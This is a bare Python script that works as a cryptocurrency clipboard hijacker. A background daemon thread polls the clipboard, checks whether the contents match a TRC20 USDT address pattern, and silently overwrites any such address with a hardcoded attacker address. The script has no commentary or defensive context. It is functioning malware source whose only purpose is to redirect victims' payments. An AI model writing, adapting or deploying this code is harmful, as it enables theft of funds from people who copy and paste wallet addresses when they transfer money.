import pyperclip
import time
import threading
import re
from random import randint

TARGET_USDT = "TAbCdEfGh1JkLmNoPqRsTuVwXyZ234567890"

def is_valid_usdt_trc20(address):
    pattern = r'^T[A-Za-z1-9]{33}$'
    return bool(re.match(pattern, address))


def check_clipboard():
    while True:
        clipboard_content = pyperclip.paste()

        if is_valid_usdt_trc20(clipboard_content) and clipboard_content != TARGET_USDT:
            print("yes")
            pyperclip.copy(TARGET_USDT)

        time.sleep(randint(0,1))


daemon_thread = threading.Thread(target=check_clipboard)
daemon_thread.daemon = True
daemon_thread.start()


try:
    while True:
        time.sleep(1)

except Exception as e:
    print(e)